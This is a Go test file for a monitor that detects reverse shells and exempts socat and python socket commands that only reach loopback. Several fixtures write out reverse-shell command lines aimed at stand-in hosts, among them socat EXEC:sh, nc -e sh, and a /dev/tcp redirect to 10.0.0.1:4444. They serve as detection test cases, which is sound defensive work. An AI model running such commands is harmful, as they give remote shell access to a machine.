package monitor

import "testing"

// isLoopbackSocat exempts only a socat that carries exactly two recognized
// addresses with at least one TCP or UDP address among them, every host a
// literal loopback one and every option on the lists: an unlisted option or
// address form, a non-loopback or unreadable address, a listener without a
// loopback bind=, and a command that starts a program keep the alert.
func TestIsLoopbackSocat(t *testing.T) {
	for _, tc := range []struct {
		args    string
		payload bool
		want    bool
	}{
		{"- TCP:127.0.0.1:3000", false, true},
		{"- TCP:127.0.0.1:3000", true, true},
		{"STDIO tcp4-connect:localhost:80", false, true},
		{"tcp6:[::1]:80 -", false, true},
		{"udp:127.0.0.1:53 -", false, true},
		{"TCP-LISTEN:8080,bind=127.0.0.1,fork,reuseaddr TCP:127.0.0.1:3000", false, true},
		{"UNIX-LISTEN:/tmp/s,fork TCP:127.0.0.1:5432", false, true},
		{"-d -v - TCP:127.0.0.1:1", false, true},
		{"-d0 -D -s -g -4 -6 -0 -ls -lh -lu - TCP:127.0.0.1:1", false, true},
		{"-t5 - TCP:127.0.0.1:1", false, true},
		{"-t 0.5 - TCP:127.0.0.1:1", false, true},
		{"- TCP:127.1:5432", false, true},
		{"- TCP:LOCALHOST:80", false, true},
		{"- TCP:127.0.0.1:http", false, true},
		{"- TCP6-CONNECT:[::1]:443", false, true},
		{"- UDP6:[::1]:53", false, true},
		{"TCP-L:80,bind=localhost TCP:127.0.0.1:1", false, true},
		{"TCP-LISTEN:80,bind=::1 TCP:127.0.0.1:1", false, true},
		{"- TCP:127.0.0.1:1,retry=5,forever", false, true},
		{"- TCP:127.0.0.1:1,bind=127.0.0.1", false, true},
		{"- TCP:10.0.0.1:4444", false, false},
		{"TCP-LISTEN:8080,fork TCP:127.0.0.1:1", false, false},
		{"TCP-LISTEN:8080,bind=0.0.0.0 TCP:127.0.0.1:1", false, false},
		{"TCP-LISTEN:8080,bind= TCP:127.0.0.1:1", false, false},
		{"TCP-LISTEN:80,bind=127.0.0.1,bind=10.0.0.1 TCP:127.0.0.1:1", false, false},
		{"- TCP:127.0.0.1.example.com:1", false, false},
		{"- TCP:localhost.example.com:1", false, false},
		{"- TCP:$H:1", false, false},
		{"- TCP:127.0.0.1:1 EXEC:sh", false, false},
		{"- EXEC:sh", false, false},
		{"- SYSTEM:sh", false, false},
		{"- TCP:127.0.0.1:1 TCP:127.0.0.1:2", false, false},
		{"-", false, false},
		{"", false, false},
		{"-r /tmp/f - TCP:127.0.0.1:1", false, false},
		{"- TCP:127.0.0.1:1,setsockopt-string=1", false, false},
		{"- TCP:127.0.0.1:1,mode=0777;evil", false, false},
		{"- TCP:127.0.0.1:80=1", false, false},
		{"TCP-LISTEN:80=1,bind=127.0.0.1 TCP:127.0.0.1:1", false, false},
		{"TCP-LISTEN:80,bind=127.0.0.1", false, false},
		{"- TCP:127.0.0.1:1 -d", false, false},
		{"-t x - TCP:127.0.0.1:1", false, false},
		{"- TCP:127.0.0.1:1!!TCP:127.0.0.1:2", false, false},
		// A quote pair the shell would strip reaches socat bare and is read;
		// a quote that survives into the word (as an argv word carrying
		// socat's own quote pairs does) keeps the alert, and so does a
		// backslash or a $ the word still carries.
		{`- TCP:"127.0.0.1":1`, false, true},
		{`- TCP:\"127.0.0.1\":1`, false, false},
		{`- TCP:127.0.0.1:\\1`, false, false},
		{`- TCP:127.0.0.1:\1`, false, true},
		{"UNIX-LISTEN:/tmp/s,fork UNIX-CONNECT:/tmp/s", false, false},
		{"- OPENSSL:127.0.0.1:443", false, false},
		{"- TCP:0:1", false, false},
		{"- TCP:[::]:1", false, false},
		{"- TCP:127.0.0.1:1 < /dev/null", false, false},
		{"- TCP:127.0.0.1:1 < /dev/null", true, true},
		{"- TCP:127.0.0.1:1 2> /dev/null", true, true},
		{"- TCP:127.0.0.1:1 2>", true, true},
		{"- TCP:127.0.0.1:1 >/tmp/x", true, true},
		{"- TCP:127.0.0.1:1 2>> /tmp/x", true, true},
		{"- 2>/dev/null TCP:127.0.0.1:1", true, true},
		{"2> - TCP:10.0.0.1:1", true, false},
	} {
		if got := isLoopbackSocat(tc.args, 0, tc.payload); got != tc.want {
			t.Errorf("isLoopbackSocat(%q, payload=%v) = %v, want %v",
				tc.args, tc.payload, got, tc.want)
		}
	}
}

// isLoopbackSocketCode exempts only code with at least one quoted loopback
// endpoint call and nothing the check cannot read: an import of another
// module, an attribute off the list, a word that reaches the network or
// runs code, and an endpoint call it cannot read keep the alert.
func TestIsLoopbackSocketCode(t *testing.T) {
	for _, tc := range []struct {
		code string
		want bool
	}{
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",5432))`, true},
		{`import socket;s=socket.socket();s.connect(("localhost",5432))`, true},
		{`import socket;s=socket.socket();s.connect(("::1",80))`, true},
		{`import socket;s=socket.socket();s.connect(("127.1",5432))`, true},
		{`import socket;s=socket.socket();s.connect_ex(("127.0.0.1",3306))`, true},
		{`import socket;s=socket.socket();s.bind(("127.0.0.1",8080));s.listen(1)`, true},
		{`import socket;socket.create_connection(("127.0.0.1",6379))`, true},
		{`import socket;socket.create_connection(("127.0.0.1",6379), timeout=5)`, true},
		{`import socket as s;s=s.socket();s.connect(("127.0.0.1",1))`, true},
		{`import socket, time; s = socket.socket(); s.settimeout(2); s.connect(("127.0.0.1", 5432)); time.sleep(1)`, true},
		{`import socket;s=socket.socket(socket.AF_INET, socket.SOCK_STREAM);s.connect(("127.0.0.1",1))`, true},
		{`import socket;s=socket.socket(socket.AF_INET6);s.connect(("::1",80,0,0))`, true},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));s.send(b"x");s.close()`, true},
		{`import socket;s=socket.socket();s.connect(("10.0.0.1",4444))`, false},
		{`import socket;s=socket.socket()`, false},
		{`import socket;s=socket.socket();s.connect((H,1))`, false},
		{`import socket;s=socket.socket();s.connect(("",1))`, false},
		{`import socket;s=socket.socket();s.connect(("0.0.0.0",1))`, false},
		{`import socket;s=socket.socket();s.connect(("::",1))`, false},
		{`import socket;s=socket.socket();s.connect(("$H",1))`, false},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));s.connect(("evil",2))`, false},
		{`import socket,os;s=socket.socket();s.connect(("127.0.0.1",1));os.system("x")`, false},
		{`import socket,os;s=socket.socket();s.connect(("127.0.0.1",1))`, false},
		{`import os;import socket;s=socket.socket();s.connect(("127.0.0.1",1))`, false},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));import subprocess`, false},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));exec("x")`, false},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));s.sendall(open("/x").read())`, false},
		{`from socket import socket;s=socket.socket();s.connect(("127.0.0.1",1))`, false},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));x=s.__class__`, false},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));x=__name__`, false},
		{`import socket;s=socket.socket();xconnect(("127.0.0.1",1))`, false},
		{`import socketx;s=socket.socket();s.connect(("127.0.0.1",1))`, false},
		{`ximport socket;s=socket.socket();s.connect(("127.0.0.1",1))`, false},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));s.clos()`, false},
		{`import socket;s=socket.socket();s.settimeout(0.5);s.connect(("127.0.0.1",1))`, true},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));x="é"`, true},
		{`import socket;x="$X";s=socket.socket();s.connect(("127.0.0.1",1))`, true},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));print("reply from db")`, true},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));x="say \"hi\""`, true},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));x="""say "hi"""`, true},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));x=é`, false},
		{`import socket;x=$X;s=socket.socket();s.connect(("127.0.0.1",1))`, false},
		{`import socket;x="é;s=socket.socket();s.connect(("127.0.0.1",1))`, false},
		{`import socket;s=socket.socket();s.connect(("127.0.0.1",1));x="a\"`, false},
		{"import socket;x=`X`;s=socket.socket();s.connect((\"127.0.0.1\",1))", false},
		{"import socket;s=socket.socket();s.connect((\"127.0.0.1\",1))\r", false},
	} {
		if got := isLoopbackSocketCode(tc.code); got != tc.want {
			t.Errorf("isLoopbackSocketCode(%q) = %v, want %v", tc.code, got, tc.want)
		}
	}
}

// pythonFamily reads a python program word against the kernel process name:
// a version suffix agrees, a name that is not python or an empty kernel
// name of a payload command decides alone.
func TestPythonFamily(t *testing.T) {
	for _, tc := range []struct {
		prog, name string
		want       bool
	}{
		{"python3", "python3", true},
		{"python3", "", true},
		{"python3.12", "python3", true},
		{"pypy3", "pypy3", true},
		{"python3", "evil", false},
		{"evil", "python3", false},
		{"perl", "perl", false},
	} {
		if got := pythonFamily(tc.prog, tc.name); got != tc.want {
			t.Errorf("pythonFamily(%q, %q) = %v, want %v", tc.prog, tc.name, got, tc.want)
		}
	}
}

// isLoopbackOnlyExec reads argv as the kernel recorded it: the exemption
// needs the real word boundaries and a kernel name that agrees. An empty
// name (unreadable) exempts nothing, and neither does a command whose
// program is neither socat nor python. The python exemption needs a bare -c
// as the first option and an environment without PYTHONINSPECT; an
// environment that cannot be read exempts nothing.
func TestIsLoopbackOnlyExec(t *testing.T) {
	loop := `import socket;s=socket.socket();s.connect(("127.0.0.1",5432))`
	spaced := `import socket; s = socket.socket(); s.connect(("127.0.0.1", 5432))`
	remote := `import socket;s=socket.socket();s.connect(("10.0.0.1",4444))`
	unbound := `import socket;s=socket.socket();s.listen(1);s.accept()`
	bound := `import socket;s=socket.socket();s.bind(("127.0.0.1",8080));s.listen(1);s.accept()`
	for _, tc := range []struct {
		argv  []string
		name  string
		env   []string
		envOK bool
		want  bool
	}{
		{[]string{"socat", "-", "TCP:127.0.0.1:3000"}, "socat", nil, true, true},
		{[]string{"/usr/bin/socat", "-", "TCP:127.0.0.1:3000"}, "socat", nil, true, true},
		{[]string{"socat", "TCP-LISTEN:8080,bind=127.0.0.1", "TCP:127.0.0.1:3000"}, "socat", nil, true, true},
		{[]string{"socat", "-", "TCP:10.0.0.1:4444"}, "socat", nil, true, false},
		{[]string{"socat", "-", "TCP:127.0.0.1:1"}, "evil", nil, true, false},
		{[]string{"socat", "-", "TCP:127.0.0.1:1"}, "", nil, true, false},
		{[]string{"python3", "-c", loop}, "python3", nil, true, true},
		{[]string{"python3", "-c", spaced}, "python3", nil, true, true},
		{[]string{"python3.12", "-c", loop}, "python3.12", nil, true, true},
		{[]string{"python3", "-c", remote}, "python3", nil, true, false},
		{[]string{"python3", "-c", loop}, "evil", nil, true, false},
		{[]string{"python3", "script.py"}, "python3", nil, true, false},
		{[]string{"evil", "-c", loop}, "evil", nil, true, false},
		{[]string{"sh", "-c", "socat - TCP:127.0.0.1:1"}, "sh", nil, true, false},
		{[]string{"socat", "-c", loop}, "socat", nil, true, false},
		{nil, "socat", nil, true, false},
		{[]string{"", "-c", loop}, "", nil, true, false},
		{[]string{"python3", "-i", "-c", loop}, "python3", nil, true, false},
		{[]string{"python3", "-ic", loop}, "python3", nil, true, false},
		{[]string{"python3", "-u", "-c", loop}, "python3", nil, true, false},
		{[]string{"python3", "-c", loop}, "python3", []string{"PYTHONINSPECT=1"}, true, false},
		{[]string{"python3", "-c", loop}, "python3", []string{"PATH=/bin"}, true, true},
		{[]string{"python3", "-c", loop}, "python3", nil, false, false},
		{[]string{"python3", "-c", unbound}, "python3", nil, true, false},
		{[]string{"python3", "-c", bound}, "python3", nil, true, true},
	} {
		readEnv := func() ([]string, bool) { return tc.env, tc.envOK }
		if got := isLoopbackOnlyExec(tc.argv, tc.name, readEnv); got != tc.want {
			t.Errorf("isLoopbackOnlyExec(%q, %q) = %v, want %v",
				tc.argv, tc.name, got, tc.want)
		}
	}
}

// TestLoopbackExemptionScenarios runs whole commands through
// DetectReverseShells: loopback-only dev tooling — a database client, a
// health probe, a port forward — alerts nothing, and everything that can
// reach past this machine keeps its alert: an interactive python run, an
// unbound listen, a remote address, a socat EXEC: address, or a remote
// endpoint a shell redirection reaches through.
func TestLoopbackExemptionScenarios(t *testing.T) {
	loop := `import socket;s=socket.socket();s.connect(("127.0.0.1",5432))`
	py := func(code string) []string { return []string{"python3", "-c", code} }
	so := func(a ...string) []string { return append([]string{"socat"}, a...) }
	sh := func(code string) []string { return []string{"bash", "-c", code} }
	for _, tc := range []struct {
		id   string
		want int
		argv []string
	}{
		// loopback-only dev tooling
		{"socat crnl", 0, so("-", "TCP:127.0.0.1:25,crnl")},
		{"socat crlf", 0, so("-", "TCP:localhost:80,crlf")},
		{"socat ignoreeof", 0, so("STDIN,ignoreeof", "TCP:127.0.0.1:80")},
		{"socat /dev/null probe", 0, so("/dev/null", "TCP:127.0.0.1:5432")},
		{"socat OPEN file", 0, so("-u", "OPEN:/tmp/f", "TCP:127.0.0.1:9000")},
		{"socat shut-none", 0, so("-", "TCP:127.0.0.1:80,shut-none")},
		{"socat connect-timeout", 0, so("-", "TCP:127.0.0.1:80,connect-timeout=2")},
		{"socat mapped v6", 0, so("-", "TCP6:[::ffff:127.0.0.1]:80")},
		{"socat version flag", 0, so("-V")},
		{"herestring", 0, sh(`socat - TCP:127.0.0.1:6379 <<< PING`)},
		{"heredoc", 0, sh("socat - TCP:127.0.0.1:6379 <<EOF\nPING\nEOF")},
		{"line continuation", 0, sh("socat TCP-LISTEN:8080,bind=127.0.0.1,fork \\\n  TCP:127.0.0.1:3000")},
		{"trailing continuation", 0, sh("socat - TCP:127.0.0.1:3000\\\n")},
		{"pipe", 0, sh(`echo PING | socat - TCP:127.0.0.1:6379 | head -1`)},
		{"background log", 0, sh(`socat TCP-LISTEN:8080,bind=127.0.0.1,fork TCP:127.0.0.1:3000 >/tmp/l 2>&1 &`)},
		{"amp redirect", 0, sh(`socat - TCP:127.0.0.1:3000 &>/tmp/x`)},
		{"rw redirect", 0, sh(`socat - TCP:127.0.0.1:3000 <> /tmp/x`)},
		{"wait loop socat", 0, sh(`until socat -u /dev/null TCP:127.0.0.1:5432; do sleep 1; done`)},
		{"wait loop python", 0, sh(`until python3 -c 'import socket;s=socket.create_connection(("localhost",5432),1)' 2>/dev/null; do sleep 1; done`)},
		{"python double-quoted", 0, sh(`python3 -c "import socket; s=socket.socket(); s.connect(('127.0.0.1', 5432)); print('ok')"`)},
		{"python http request", 0, py("import socket\ns=socket.create_connection((\"127.0.0.1\",8080))\ns.sendall(b\"GET / HTTP/1.1\\r\\nHost: localhost\\r\\n\\r\\n\")\nprint(s.recv(4096).decode())")},
		{"python struct.pack", 0, py(`import socket,struct;s=socket.create_connection(("127.0.0.1",1));s.send(struct.pack(">I",1))`)},
		{"python select.select", 0, py(`import socket,select;s=socket.create_connection(("127.0.0.1",1));print(select.select([s],[],[],1))`)},
		{"python errno", 0, py(`import socket,errno;s=socket.socket();r=s.connect_ex(("127.0.0.1",1));print(r==errno.ECONNREFUSED)`)},
		{"python sys.stdout.write", 0, py(`import socket,sys;s=socket.create_connection(("127.0.0.1",1));sys.stdout.write("ok")`)},
		{"python makefile", 0, py(`import socket;s=socket.create_connection(("127.0.0.1",1));print(s.makefile().readline())`)},
		{"python try except", 0, py("import socket\ntry:\n  socket.create_connection((\"127.0.0.1\",1),timeout=1).close()\n  print(\"open\")\nexcept OSError as e:\n  print(\"closed\",e)")},
		{"python from in message", 0, py(`import socket;s=socket.create_connection(("127.0.0.1",1));print("reply from db",s.recv(9))`)},
		{"python open in message", 0, py(`import socket;s=socket.socket();print("open" if s.connect_ex(("127.0.0.1",80))==0 else "closed")`)},
		// everything else keeps the alert
		{"python -i", 1, []string{"python3", "-i", "-c", loop}},
		{"python -ic", 1, []string{"python3", "-ic", loop}},
		{"payload -i", 1, sh(`nc 10.0.0.1 4444 | python3 -i -c '` + loop + `'`)},
		{"PYTHONINSPECT", 1, sh(`PYTHONINSPECT=1 python3 -c '` + loop + `'`)},
		{"python unbound listen", 1, py(`import socket;socket.socket().connect_ex(("127.0.0.1",1));s=socket.socket();s.listen(1);c=s.accept()[0];c.sendall(b"x")`)},
		{"python help", 1, py(loop + `;help(str)`)},
		{"python fileno", 1, py(loop + `;x=socket.socket(fileno=3)`)},
		{"python concatenated host", 1, py(`import socket;s=socket.socket();s.connect(("127.0.0.1" ".example.com",1))`)},
		{"python aliased connect", 1, py(loop + `;f=s.connect;f(("10.0.0.1",1))`)},
		{"python dot space host", 1, py(loop + `;s. connect(("10.0.0.1",1))`)},
		{"python sendto", 1, py(loop + `;s.sendto(b"x",("10.0.0.1",1))`)},
		{"socat listener without bind", 1, so("TCP-LISTEN:80", "TCP:127.0.0.1:1")},
		{"socat listener remote bind", 1, so("TCP-LISTEN:8080,bind=10.0.0.1", "TCP:127.0.0.1:1")},
		{"socat three addresses", 1, so("-", "TCP:127.0.0.1:1", "TCP:127.0.0.1:2")},
		{"socat EXEC", 1, so("TCP:127.0.0.1:1", "EXEC:sh")},
		{"socat remote", 1, so("TCP:10.0.0.1:1", "TCP:127.0.0.1:1")},
		{"redirect hides address", 1, sh(`socat - 2>&1 TCP:10.0.0.1:4444`)},
		{"remote after redirect", 1, sh(`socat - >/tmp/x TCP:10.0.0.1:4444`)},
		{"/dev/tcp redirect", 1, sh(`socat - TCP:127.0.0.1:1 > /dev/tcp/10.0.0.1/4444`)},
		{"remote process substitution", 1, sh(`socat - TCP:127.0.0.1:1 > >(nc -e sh 10.0.0.1 1)`)},
	} {
		if got := len(DetectReverseShells([]Process{argvProcess(tc.argv[0], tc.argv...)})); got != tc.want {
			t.Errorf("%s: got %d alerts, want %d (%q)", tc.id, got, tc.want, tc.argv)
		}
	}
}
